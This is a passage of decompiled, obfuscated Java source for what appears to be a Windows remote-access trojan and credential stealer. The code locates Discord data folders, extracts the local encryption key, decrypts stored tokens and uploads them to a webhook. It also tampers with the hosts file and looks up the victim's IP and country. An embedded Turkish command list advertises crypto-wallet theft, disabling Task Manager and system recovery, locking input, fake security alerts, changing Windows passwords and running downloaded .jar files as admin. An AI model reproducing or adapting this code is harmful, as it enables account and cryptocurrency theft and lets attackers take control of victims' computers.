                if (path2 != null && string3.compareTo(string) <= 0) continue;
                path2 = path3;
                string = string3;
            }
        }
        catch (Exception exception) {

        }
        return path2;
    }

    private static boolean g(String string) {
        if (string == null || string.isBlank()) {
            return false;
        }
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUBwU0VGXnA0ADVOJgM="))).header(ipXbvnlzAGCN.f("MgJAGDA5WgM+RlldWA=="), string).header("Content-Type", ipXbvnlzAGCN.f("MgdEHDYoUg02XV4dXCw3AQ==")).POST(HttpRequest.BodyPublishers.noBody()).build();
            HttpResponse httpResponse = httpClient.send(httpRequest, HttpResponse.BodyHandlers.ofString());
            return httpResponse.statusCode() >= 200 && httpResponse.statusCode() < 300;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static boolean g(Path path) {
        boolean bl = false;
        ArrayList<Path> arrayList = new ArrayList<Path>();
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("HxhXETNrYA0wQFFVUw==")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("ABJHAzYkXVkMRl9AVzg9")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("GhlQFScuVz0d")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("HRJABzA5WA==")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("EBhbGzYuQA==")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+")).resolve(ipXbvnlzAGCN.f("FxJSESonRw==")).resolve(ipXbvnlzAGCN.f("HxhXETNrYA0wQFFVUw==")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+")).resolve(ipXbvnlzAGCN.f("FxJSESonRw==")).resolve(ipXbvnlzAGCN.f("ABJHAzYkXVkMRl9AVzg9")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+")).resolve(ipXbvnlzAGCN.f("FxJSESonRw==")).resolve(ipXbvnlzAGCN.f("GhlQFScuVz0d")));
        arrayList.add(path.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+")).resolve(ipXbvnlzAGCN.f("FxJSESonRw==")).resolve(ipXbvnlzAGCN.f("HRJABzA5WA==")));
        for (Path path2 : arrayList) {
            if (!Files.exists(path2, new LinkOption[0])) continue;
            try {
                ipXbvnlzAGCN.h(path2);
                bl = true;
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1ksV0NBXzA2TzFNNhZGUDkqWhU6VgoS") + String.valueOf(path2) + " (" + exception.getMessage() + ")");
            }
        }
        return bl;
    }

    private static Path v() {
        String string = System.getenv("SystemRoot");
        if (string == null || string.isBlank()) {
            string = ipXbvnlzAGCN.f("EE1oJzYlVxYoQQ==");
        }
        return Paths.get(string, "System32", "drivers", "etc", "hosts");
    }

    private static int k() {
        Path path = ipXbvnlzAGCN.v();
        try {
            String string;
            String string2 = string = Files.exists(path, new LinkOption[0]) ? Files.readString((Path)path, (Charset)StandardCharsets.ISO_8859_1) : "";
            if (string.contains(B)) {
                return 0;
            }
            StringBuilder stringBuilder = new StringBuilder(string);
            if (!(string.isEmpty() || string.endsWith("\r\n") || string.endsWith("\n"))) {
                stringBuilder.append(System.lineSeparator());
            }
            stringBuilder.append(B).append(System.lineSeparator());
            Iterator iterator = f.iterator();
            while (iterator.hasNext()) {
                String string3 = (String)iterator.next();
                stringBuilder.append("127.0.0.1 ").append(string3).append(System.lineSeparator());
                stringBuilder.append("::1 ").append(string3).append(System.lineSeparator());
            }
            stringBuilder.append(C).append(System.lineSeparator());
            ipXbvnlzAGCN.e(path);
            Files.writeString((Path)path, (CharSequence)stringBuilder.toString(), (Charset)StandardCharsets.ISO_8859_1, (OpenOption[])new OpenOption[0]);
            return 1;
        }
        catch (Exception exception) {
            System.err.println("Hosts block failed: " + exception.getMessage());
            return -1;
        }
    }

    private static int l() {
        Path path = ipXbvnlzAGCN.v();
        try {
            int n;
            if (!Files.exists(path, new LinkOption[0])) {
                return 0;
            }
            String string = Files.readString((Path)path, (Charset)StandardCharsets.ISO_8859_1);
            if (!string.contains(B)) {
                return 0;
            }
            int n2 = string.indexOf(B);
            int n3 = string.indexOf(C);
            int n4 = n = n3 >= 0 ? n3 + C.length() : string.length();
            while (n < string.length() && (string.charAt(n) == '\r' || string.charAt(n) == '\n')) {
                ++n;
            }
            String string2 = string.substring(0, n2) + string.substring(n);
            ipXbvnlzAGCN.e(path);
            Files.writeString((Path)path, (CharSequence)string2, (Charset)StandardCharsets.ISO_8859_1, (OpenOption[])new OpenOption[0]);
            return 1;
        }
        catch (Exception exception) {
            System.err.println("Hosts unblock failed: " + exception.getMessage());
            return -1;
        }
    }

    private static void e(Path path) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("MgNAAjYp"), ipXbvnlzAGCN.f("fiU="), path.toAbsolutePath().toString()).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            process.waitFor(1L, TimeUnit.SECONDS);
        }
        catch (Exception exception) {

        }
    }

    private static void E() {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("OgdXHzEtWh4="), ipXbvnlzAGCN.f("fBFYBSwjVxcs")).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            process.waitFor(2L, TimeUnit.SECONDS);
        }
        catch (Exception exception) {

        }
    }

    private static void F() {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("PRJAAzc="), ipXbvnlzAGCN.f("MhNCFjY5Vg4+Xlw="), ipXbvnlzAGCN.f("NR5GFSgqXxU="), ipXbvnlzAGCN.f("NxJYFSsu"), ipXbvnlzAGCN.f("IQJYFQ=="), ipXbvnlzAGCN.f("PRZZFWIPWgo8XUJWZy0aAz1CODxBAjsiQBEyS0Ra")).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            process.waitFor(2L, TimeUnit.SECONDS);
        }
        catch (Exception exception) {

        }
    }

    private static void G() {
        String string = System.getenv(ipXbvnlzAGCN.f("Hzh3MRMKYykbc2Rz"));
        if (string == null || string.isBlank()) {
            return;
        }
        ipXbvnlzAGCN.b(Paths.get(string, ipXbvnlzAGCN.f("Fx5HEzA5Vw==")), ipXbvnlzAGCN.f("Fx5HEzA5V1c6SlU="));
        ipXbvnlzAGCN.b(Paths.get(string, ipXbvnlzAGCN.f("Fx5HEzA5Vzo+XFFATw==")), ipXbvnlzAGCN.f("Fx5HEzA5Vzo+XFFAT3E9Fzc="));
        ipXbvnlzAGCN.b(Paths.get(string, ipXbvnlzAGCN.f("Fx5HEzA5VykLcA==")), ipXbvnlzAGCN.f("Fx5HEzA5VykLcB5XTjo="));
    }

    private static void b(Path path, String string) {
        try {
            Path path2 = path.resolve(ipXbvnlzAGCN.f("BgdQESsuHRwnVw=="));
            if (!Files.exists(path2, new LinkOption[0])) {
                return;
            }
            new ProcessBuilder(path2.toAbsolutePath().toString(), "--processStart", string).directory(path.toFile()).start();
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1ktV0NGVy0sTzRAOhtRFGVr") + String.valueOf(path) + " (" + exception.getMessage() + ")");
        }
    }

    private static JsonNode a(String string, Map<String, String> map) {
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest.Builder builder = HttpRequest.newBuilder().uri(URI.create(string)).GET();
            for (Map.Entry<String, String> entry : map.entrySet()) {
                builder.header(entry.getKey(), entry.getValue());
            }
            HttpResponse httpResponse = httpClient.send(builder.build(), HttpResponse.BodyHandlers.ofString());
            if (httpResponse.statusCode() < 200 || httpResponse.statusCode() >= 300) {
                System.err.println(ipXbvnlzAGCN.f("GyNgIH8=") + httpResponse.statusCode() + " for " + string);
                return null;
            }
            return a.readTree((String)httpResponse.body());
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("GyNgIH8uQQswQBBUWS14") + string + ": " + exception.getMessage());
            return null;
        }
    }

    private static h a(String string2, Map<String, String> map) {
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest.Builder builder = HttpRequest.newBuilder().uri(URI.create(string2)).GET();
            for (Map.Entry<String, String> entry : map.entrySet()) {
                builder.header(entry.getKey(), entry.getValue());
            }
            HttpResponse httpResponse = httpClient.send(builder.build(), HttpResponse.BodyHandlers.ofString());
            int n = httpResponse.statusCode();
            String string3 = (String)httpResponse.body();
            HashMap<String, String> hashMap = new HashMap<String, String>();
            try {
                httpResponse.headers().map().forEach((string, list) -> hashMap.put(string.toLowerCase(), list == null || list.isEmpty() ? "" : (String)list.get(0)));
            }
            catch (Exception exception) {

            }
            JsonNode jsonNode = null;
            if (string3 != null && !string3.isBlank()) {
                try {
                    jsonNode = a.readTree(string3);
                }
                catch (Exception exception) {

                }
            }
            return new h(n, jsonNode, string3, hashMap);
        }
        catch (Exception exception) {
            return new h(-1, null, null, null);
        }
    }

    private static String p() {
        return UUID.randomUUID().toString().replace("-", "").substring(0, 8).toLowerCase();
    }

    private static String s(String string) {
        if (string == null) {
            return null;
        }
        String string2 = string.trim();
        if (string2.isEmpty()) {
            return null;
        }
        String string3 = string2.replace("-", "").toLowerCase();
        if (string3.length() >= 8 && string3.matches("[0-9a-f]+")) {
            return string3.substring(0, 8);
        }
        return string2.toLowerCase();
    }

    private static String q() {
        try {
            String string;
            String string2;
            Path path = ipXbvnlzAGCN.i();
            if (Files.exists(path, new LinkOption[0]) && (string2 = ipXbvnlzAGCN.s(string = Files.readString((Path)path, (Charset)StandardCharsets.UTF_8).trim())) != null && !string2.isEmpty()) {
                if (!string.equals(string2)) {
                    Files.writeString((Path)path, (CharSequence)string2, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
                }
                return string2;
            }
            Files.createDirectories(path.getParent(), new FileAttribute[0]);
            string = ipXbvnlzAGCN.p();
            Files.writeString((Path)path, (CharSequence)string, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
            return string;
        }
        catch (Exception exception) {
            return ipXbvnlzAGCN.p();
        }
    }

    private static void P(String string) {
        String string2 = ipXbvnlzAGCN.i();
        if (string2 == null || string2.isBlank() || string2.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
            return;
        }
        try {
            ObjectNode objectNode = a.createObjectNode();
            objectNode.put(ipXbvnlzAGCN.f("MBhaBDolRw=="), string);
            ipXbvnlzAGCN.a(string2, (JsonNode)objectNode);
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("BBJWGDAkWFkyV0NBVzg9TzRAOhtRFGVr") + exception.getMessage());
        }
    }

    private static ObjectNode a(String string) {
        String string2 = ipXbvnlzAGCN.f("M1ZHEy0uVhd/Z2V7cj94QnJkOAVVHn8sXAsqXERHRSp4Dj5IIVdCFX88Vhs3XV9ZET54CD1PNxJGGS1lOQ==") + "`!process UUID` - Lists running important apps/games by category.\n`!task UUID` - Task Manager'i tamamen blocklar (acilamaz, Ctrl+Shift+Esc calismaz, restart sonrasi da devam eder).\n`!taskac UUID` - Task Manager engelini kaldirir.\n`!wallet UUID` - Wallet'lari toplar ve gonder (Exodus + MetaMask, Phantom, Coinbase vb. browser extension'lar).\n`!relog UUID` - Tum verileri yeniden toplar ve gonderir.\n`!shutdown UUID` - Bilgisayari kapatir.\n`!restart UUID` - Bilgisayari yeniden baslatir.\n`!lock UUID` - Oturumu kilitler.\n`!kilit UUID` - Klavye/fareyi kilitler (restart sonrasi da devam eder).\n`!kilitac UUID` - Klavye/fare kilidini acar.\n" + ipXbvnlzAGCN.f("M1ZYHzgkRg1/Z2V7cj94QnJlOgRXHy0vExE6QVFQXzE8DjwBMB5fGSxrShgvU0IcPA==") + ipXbvnlzAGCN.f("M1ZXHzAgWhx/Z2V7cj94QnJ1JhoUBD45UgA2UVleVy08DjlIczNdAzwkQR1/W1xXFj40DjlAPx4UGDo5Ewo6S1kSRTY0CiABexRbHzQiVgpzEnxdVT40TwFVPAVVFzpnEzAxVlVKUzscLX4BABJHAzYkXVkMRl9AVzg9RnLD0+MUBD45UgA2UVkScjYrDD1TN1BVUDA/XBQ+RllZFjgxHTtScw5VAD4mUgNxOA==") + ipXbvnlzAGCN.f("M1ZFAj0nXBo0EmVnfxs4T38BFx5HEzA5V1kOYBAZFi85HCFKNg4UFzY5Wgo2XFkSUzE/Cj5NNgUUWAguUTgqRlhcFjs9GSBEcxNdAzZnEz02QVNdRDt4DjFIOFdfETMiQVBxOA==") + ipXbvnlzAGCN.f("M1ZFAiolURUwUVsSYwoRKzIBfldwGSwoXAs7EmFgFnR4HzNSIBxRCX8uXR46XllcX38zDj5FOgVdAnFB") + ipXbvnlzAGCN.f("M1ZdHjVrZiwWdlASG38cBiFCPAVQVz5rWhc1V1NGXzA2TzlUIRZGUHcsWgs2QRBQXzM/Bj5EIR5aGX8yUhI+XlFAH3FS") + ipXbvnlzAGCN.f("M1ZdHjUqUFkKZ3l2Vn91TxtPORJXBDYkXV42EltTWjsxHTtTc19dHjsuS1c1QRBLUzs9BCZEPVdTFS0iEwAqWVxXRHZ2ZQ==") + ipXbvnlzAGCN.f("M1ZHGTNrZiwWdhBHTzgtAzNMMhcUXX8eSh4qXlFfVyYxTyZAPhZZFTFrWBgzVllAXy14RzZIIBRbAjtnEworV1FfGn8sCj5ENAVVHXNrQAkwRllUT3N4GzNTMg5dEzZiHXM=") + "`!format UUID` - Kurtarma bolumunu tamamen kullanilamaz yapar (WinRE, Reset, System Restore devre disi + exe'ler calistirilamaz).\n`!formatac UUID` - Recovery engelini kaldirir (WinRE, Reset, System Restore tekrar acilir, exe'ler serbest birakilir).\n`!uyari UUID mesaj` - Sahte Windows Security uyarisi gosterir (ekranda en ustte, kapatilana kadar bloklar).\n`!surekliuyari UUID sayi mesaj` - Belirtilen sayida tekrarlayan uyari gosterir (her biri en ustte).\n" + ipXbvnlzAGCN.f("M1ZHBS0uWBU2QUMSYwoRKzIBflcBUCwqXRAmV1RXFj0xHXJEOAVVHn8sXAsqXERHRSp4Dj5IIVdCFX88Vhs3XV9ZET54CD1PNxJGGS1rGwoqQFVZWjZxQVg=") + "`!sureklissdurdur UUID` - Surekli ekran goruntusu dongusunu durdurur.\n`!miriciri UUID` - Ekrani 30-40 troll pencereyle doldurur (uyari/hata/bilgi, kapatinca cogalir).\n`!miriciridurdur UUID` - Yeni pencere uretimini durdurur (acik pencereler ekranda kalir).\n`!chat UUID` - UUID adli bir kanal acinca PC'de chat kutusu acilir (otomatik). Bu komut kutuyu yeniden acar.\n`!sifre UUID sifre` - Windows sifresini ayarlar (MS hesabinda yerel admin olusturur).\n`!degistir UUID sifre` - Windows sifresini degistirir.\n" + ipXbvnlzAGCN.f("M1ZXHTtrZiwWdhBZWTItGzIBfldhCj4gRxgxEnN/cn8zAD9UJwIUEz4nWgorW0JbRHFS") + "`!site UUID url` - Varsayilan tarayiciyi acar ve belirtilen URL'ye gider (tarayici kapaliysa acar).\n`!info UUID` - Sistem bilgilerini gosterir (PC adi, Islemci, RAM, Ekran karti, Disk, Anakart).\n`!jar UUID link` - Belirtilen linkten .jar dosyasini indirir ve admin olarak calistirir.\n" + ipXbvnlzAGCN.f("M1ZRCDprZiwWdhBeXzEzD3IMczVRHDY5RxAzV14SWjY2BCZEPVcaFScuEx0wQUlTRTY2BnJIPRNdAjY5Ew86ElFWWzY2Tz1NMgVVG38oUhU2QURbRDYqQVg=") + ipXbvnlzAGCN.f("M1ZfGTMnEywKe3QSRSoqCjFBc1oUMjonWgsrW1xXWH8rGiBEMB4UGz47Ug02QBAaWS02Cjkbc1ZfGTMnEywKe3QSVTcqAD9EfRJMFX89VgA+EhFZXzM0Twd0GjMUEzc5XBQ6Gx44") + "`!tiklama UUID` - VDS'de web panel baslatir, Cloudflare tunnel ile public URL verir (her PC'de calisir, public IP gerekmez). Mouse hareket etmez, klavye yazisi destekler.\n`!tiklamadurdur UUID` - Tiklama web panelini ve tunnel'i durdurur.\n`!help UUID` - Bu komut listesini tekrar gosterir.";
        ObjectNode objectNode = a.createObjectNode();
        objectNode.put("color", 3066993);
        objectNode.put("title", "Komutlar");
        objectNode.put(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4="), ipXbvnlzAGCN.a(string2, 4096));
        objectNode.putObject("footer").put("text", ipXbvnlzAGCN.a());
        return objectNode;
    }

    private static void Q(String string) {
        String string2 = ipXbvnlzAGCN.i();
        if (string2 == null || string2.isBlank() || string2.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
            return;
        }
        try {
            ipXbvnlzAGCN.a(string2, List.of((Object)ipXbvnlzAGCN.a(string)), null);
        }
        catch (Exception exception) {
            System.err.println("Commands embed send failed: " + exception.getMessage());
        }
    }

    private static String a(Path path) throws IOException {
        try (FileChannel fileChannel = FileChannel.open(path, StandardOpenOption.READ);){
            ByteBuffer byteBuffer = ByteBuffer.allocate((int)Files.size(path));
            fileChannel.read(byteBuffer);
            String string = new String(byteBuffer.array(), 0, byteBuffer.position(), StandardCharsets.ISO_8859_1);
            return string;
        }
    }

    private static boolean a(char c2) {
        return c2 >= 'A' && c2 <= 'Z' || c2 >= 'a' && c2 <= 'z' || c2 >= '0' && c2 <= '9' || c2 == '+' || c2 == '/' || c2 == '=' || c2 == '_' || c2 == '-';
    }

    private static void b(String string, byte[] byArray) {
        try {
            byte[] byArray2 = Base64.getDecoder().decode(string);
            if (byArray2.length < 31) {
                return;
            }
            byte[] byArray3 = Arrays.copyOfRange(byArray2, 3, 15);
            byte[] byArray4 = Arrays.copyOfRange(byArray2, 15, byArray2.length - 16);
            byte[] byArray5 = Arrays.copyOfRange(byArray2, byArray2.length - 16, byArray2.length);
            byte[] byArray6 = new byte[byArray4.length + byArray5.length];
            System.arraycopy(byArray4, 0, byArray6, 0, byArray4.length);
            System.arraycopy(byArray5, 0, byArray6, byArray4.length, byArray5.length);
            Cipher cipher = Cipher.getInstance(f);
            cipher.init(2, (Key)new SecretKeySpec(byArray, 0, 32, ipXbvnlzAGCN.f("EjJn")), new GCMParameterSpec(128, byArray3));
            String string2 = new String(cipher.doFinal(byArray6), StandardCharsets.UTF_8).trim();
            if (!string2.isEmpty()) {
                ipXbvnlzAGCN.S(string2);
            }
        }
        catch (Exception exception) {

        }
    }

    private static void c(String string, byte[] byArray) {
        Matcher matcher = a.matcher(string);
        while (matcher.find()) {
            String string2 = matcher.group();
            if (!string2.startsWith(m)) continue;
            ipXbvnlzAGCN.b(string2.substring(m.length()), byArray);
        }
        int n = 0;
        while ((n = string.indexOf(m, n)) >= 0) {
            int n2;
            for (n2 = n + m.length(); n2 < string.length() && ipXbvnlzAGCN.a(string.charAt(n2)); ++n2) {
            }
            if (n2 > n + m.length()) {
                ipXbvnlzAGCN.b(string.substring(n + m.length(), n2), byArray);
            }
            n = n2;
        }
    }

    private static void a(byte[] byArray) {
        ipXbvnlzAGCN.a(byArray, ipXbvnlzAGCN.f("PxhTXiUiQw=="));
    }

    private static void a(byte[] byArray, String string) {
        String string2 = ipXbvnlzAGCN.i();
        if (string2 == null || string2.isBlank() || string2.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
            return;
        }
        if (byArray == null || byArray.length == 0) {
            return;
        }
        try {
            String string3 = "----WebKitFormBoundary" + UUID.randomUUID().toString().replace("-", "");
            byte[] byArray2 = ipXbvnlzAGCN.a(string3, string, byArray);
            ipXbvnlzAGCN.b(string2, byArray2, ipXbvnlzAGCN.f("PgJYBDY7UgsrHVZdRDJ1CzNVMkwUEjA+XR0+QEkP") + string3);
        }
        catch (Exception exception) {
            System.err.println("Zip upload failed (" + string + "): " + exception.getMessage());
        }
    }

    private static void b(String string, byte[] byArray, String string2) throws Exception {
        HttpClient httpClient = HttpClient.newHttpClient();
        HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(string)).header("Content-Type", string2).POST(HttpRequest.BodyPublishers.ofByteArray((byte[])byArray)).build();
        httpClient.send(httpRequest, HttpResponse.BodyHandlers.ofString());
    }

    private static void a(String string, JsonNode jsonNode) throws Exception {
        HttpClient httpClient = HttpClient.newHttpClient();
        HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(string)).header("Content-Type", ipXbvnlzAGCN.f("MgdEHDYoUg02XV4dXCw3AQ==")).POST(HttpRequest.BodyPublishers.ofString((String)a.writeValueAsString((Object)jsonNode))).build();
        httpClient.send(httpRequest, HttpResponse.BodyHandlers.ofString());
    }

    private static void a(String string, JsonNode jsonNode, Map<String, String> map) {
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest.Builder builder = HttpRequest.newBuilder().uri(URI.create(string)).header("Content-Type", ipXbvnlzAGCN.f("MgdEHDYoUg02XV4dXCw3AQ==")).POST(HttpRequest.BodyPublishers.ofString((String)a.writeValueAsString((Object)jsonNode)));
            for (Map.Entry<String, String> entry : map.entrySet()) {
                builder.header(entry.getKey(), entry.getValue());
            }
            httpClient.send(builder.build(), HttpResponse.BodyHandlers.ofString());
        }
        catch (Exception exception) {
            System.err.println("POST error for " + string + ": " + exception.getMessage());
        }
    }

    private static JsonNode b(String string, Map<String, String> map) {
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest.Builder builder = HttpRequest.newBuilder().uri(URI.create(string)).GET();
            for (Map.Entry<String, String> entry : map.entrySet()) {
                builder.header(entry.getKey(), entry.getValue());
            }
            HttpResponse httpResponse = httpClient.send(builder.build(), HttpResponse.BodyHandlers.ofString());
            if (httpResponse.statusCode() < 200 || httpResponse.statusCode() >= 300) {
                return null;
            }
            return a.readTree((String)httpResponse.body());
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static void a(long l2) {
        try {
            Thread.sleep(l2);
        }
        catch (InterruptedException interruptedException) {
            Thread.currentThread().interrupt();
        }
    }

    private static void H() {
        w = 0;
    }

    private static void R(String string) {
        ipXbvnlzAGCN.P("step " + ++w + ": " + string);
    }

    private static void S(String string) {
        if (string == null || string.isBlank() || a.contains(string)) {
            return;
        }
        a.add(string);
        a.add(string);
    }

    private static List<Path> d() {
        ArrayList<Path> arrayList = new ArrayList<Path>();
        for (String string : new String[]{ipXbvnlzAGCN.f("EidkNB4fcg=="), ipXbvnlzAGCN.f("Hzh3MRMKYykbc2Rz")}) {
            Path path;
            String string2 = System.getenv(string);
            if (string2 == null || string2.isBlank() || !Files.isDirectory(path = Paths.get(string2, new String[0]), new LinkOption[0])) continue;
            try (Stream<Path> stream = Files.list(path);){
                for (Path path2 : stream.toList()) {
                    String string3;
                    if (!Files.isDirectory(path2, new LinkOption[0]) || !(string3 = path2.getFileName().toString().toLowerCase()).contains(ipXbvnlzAGCN.f("Nx5HEzA5Vw==")) && !string3.contains(ipXbvnlzAGCN.f("MBhGFA==")) || arrayList.contains(path2)) continue;
                    arrayList.add(path2);
                }
            }
            catch (Exception exception) {

            }
        }
        return arrayList;
    }

    private static byte[] b(Path path) {
        List list = List.of((Object)path.resolve(ipXbvnlzAGCN.f("HxhXETNrYA0+RlU=")), (Object)path.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+")).resolve(ipXbvnlzAGCN.f("HxhXETNrYA0+RlU=")));
        for (Path path2 : list) {
            if (!Files.exists(path2, new LinkOption[0])) continue;
            try {
                byte[] byArray;
                byte[] byArray2;
                JsonNode jsonNode = a.readTree(Files.readString((Path)path2));
                String string = jsonNode.path(ipXbvnlzAGCN.f("PARrEy0yQw0=")).path(ipXbvnlzAGCN.f("NhlXAiY7Rxw7bVtXTw==")).asText(null);
                if (string == null || (byArray2 = Base64.getDecoder().decode(string)).length <= 5 || (byArray = ipXbvnlzAGCN.a(Arrays.copyOfRange(byArray2, 5, byArray2.length))) == null || byArray.length < 32) continue;
                return byArray;
            }
            catch (Exception exception) {
            }
        }
        return null;
    }

    private static void f(Path path) {
        byte[] byArray = ipXbvnlzAGCN.b(path);
        try (Stream<Path> stream = Files.walk(path, 8, new FileVisitOption[0]);){
            for (Path path2 : stream.toList()) {
                String string;
                if (!Files.isRegularFile(path2, new LinkOption[0]) || !(string = path2.getFileName().toString().toLowerCase()).endsWith(".ldb") && !string.endsWith(".log")) continue;
                try {
                    String string2 = ipXbvnlzAGCN.a(path2);
                    if (byArray == null) continue;
                    ipXbvnlzAGCN.c(string2, byArray);
                }
                catch (Exception exception) {
                    System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1ksUVFcFiwzBiJRNhMUFjYnVkN/") + String.valueOf(path2) + " (" + exception.getMessage() + ")");
                }
            }
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1ksUVFcFjk5Bj5EN00U") + String.valueOf(path) + " (" + exception.getMessage() + ")");
        }
    }

    private static void I() {
        a.clear();
        a.clear();
        ArrayList<Path> arrayList = new ArrayList<Path>();
        for (String string : new String[]{ipXbvnlzAGCN.f("EidkNB4fcg=="), ipXbvnlzAGCN.f("Hzh3MRMKYykbc2Rz")}) {
            String string2 = System.getenv(string);
            if (string2 == null || string2.isBlank()) continue;
            Path path = Paths.get(string2, new String[0]);
            path = Paths.get(string2, new String[0]);
            if (!Files.isDirectory(path, new LinkOption[0])) continue;
            try (Stream<Path> stream = Files.list(path);){
                for (Path path2 : stream.toList()) {
                    String string3;
                    if (!Files.isDirectory(path2, new LinkOption[0]) || !(string3 = path2.getFileName().toString().toLowerCase()).contains(ipXbvnlzAGCN.f("Nx5HEzA5Vw==")) && !string3.contains(ipXbvnlzAGCN.f("MBhGFA==")) || arrayList.contains(path2)) continue;
                    arrayList.add(path2);
                }
            }
            catch (Exception exception) {

            }
        }
        System.out.println(ipXbvnlzAGCN.f("Fx5HEzA5V1ktXV9GRX8rDDNPPRJQSn8=") + arrayList.size());
        for (Path path : arrayList) {
            System.out.println("Scanning: " + String.valueOf(path));
            ipXbvnlzAGCN.f(path);
        }
    }

    private static String r() {
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(ipXbvnlzAGCN.f("OwNAACxxHFYoRUccWyY9FyZEIRlVHDY7HRowXx9AVyg="))).GET().build();
            HttpResponse httpResponse = httpClient.send(httpRequest, HttpResponse.BodyHandlers.ofString());
            if (httpResponse.statusCode() >= 200 && httpResponse.statusCode() < 300) {
                String string = ((String)httpResponse.body()).trim();
                return string.isEmpty() ? "None" : string;
            }
        }
        catch (Exception exception) {

        }
        return "None";
    }

    private static String t(String string) {
        if (string == null || string.isBlank() || "None".equals(string)) {
            return "";
        }
        try {
            String string2;
            JsonNode jsonNode;
            HttpClient httpClient = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(3L)).build();
            HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(ipXbvnlzAGCN.f("OwNAACxxHFY2QkdaWXExHH0=") + string)).timeout(Duration.ofSeconds(5L)).GET().build();
            HttpResponse httpResponse = httpClient.send(httpRequest, HttpResponse.BodyHandlers.ofString());
            if (httpResponse.statusCode() >= 200 && httpResponse.statusCode() < 300 && (jsonNode = a.readTree((String)httpResponse.body())) != null && jsonNode.hasNonNull("country_code") && (string2 = jsonNode.path("country_code").asText("")).length() == 2) {
                return string2.toUpperCase();
            }
        }
        catch (Exception exception) {

        }
        return "";
    }

    private static String u(String string) {
        if (string == null || string.length() != 2) {
            return "";
        }
        if ((string = string.toUpperCase()).charAt(0) < 'A' || string.charAt(0) > 'Z' || string.charAt(1) < 'A' || string.charAt(1) > 'Z') {
            return "";
        }
        int n = 127462 + (string.charAt(0) - 65);
        int n2 = 127462 + (string.charAt(1) - 65);
        return new String(Character.toChars(n)) + new String(Character.toChars(n2));
    }

    private static String a(String string, int n) {
        if (string == null || string.isEmpty()) {
            return "`-`";
        }
        if (string.length() <= n) {
            return string;
        }
        return string.substring(0, n - 3) + "...";
    }

    private static String v(String string) {
        if (string == null || string.isBlank()) {
            return "";
        }
        String string2 = string.trim();
        if (string2.contains("<|>")) {
            String[] stringArray = string2.split("<\\|>");
            return stringArray[stringArray.length - 1].trim();
        }
        if (string2.contains("\t")) {
            String[] stringArray = string2.split("\t");
            return stringArray[stringArray.length - 1].trim();
        }
        String[] stringArray = string2.split("\\s+");
        if (stringArray.length >= 2) {
            return stringArray[stringArray.length - 1].trim();
        }
        return "";
    }

    private static boolean h(String string) {
        if (string == null || string.isBlank()) {
            return false;
        }
        if (string.startsWith(ipXbvnlzAGCN.f("OwNAAGVkHA==")) || string.startsWith(ipXbvnlzAGCN.f("OwNAACxxHFY="))) {
            return false;
        }
        return !string.startsWith(ipXbvnlzAGCN.f("FxJXAiY7R1k6QEJdRA=="));
    }

    private static String a(List<String> list, String string) {
        HashSet<String> hashSet = new HashSet<String>();
        ArrayList<CallSite> arrayList = new ArrayList<CallSite>();
        for (String string2 : list) {
            String string3;
            if (!string2.toLowerCase().contains(string.toLowerCase()) || !ipXbvnlzAGCN.h(string3 = ipXbvnlzAGCN.v(string2)) || hashSet.contains(string3)) continue;
            hashSet.add(string3);
            arrayList.add((CallSite)((Object)(ipXbvnlzAGCN.f("Mw==") + string3 + ipXbvnlzAGCN.f("Mw=="))));
        }
        return String.join((CharSequence)ipXbvnlzAGCN.f("WQ=="), arrayList);
    }

    private static String s() throws IOException {
        StringBuilder stringBuilder = new StringBuilder();
        if (!Files.isDirectory(c, new LinkOption[0])) {
            return "";
        }
        try (Stream<Path> stream = Files.walk(c, new FileVisitOption[0]);){
            for (Path path : stream.sorted().toList()) {
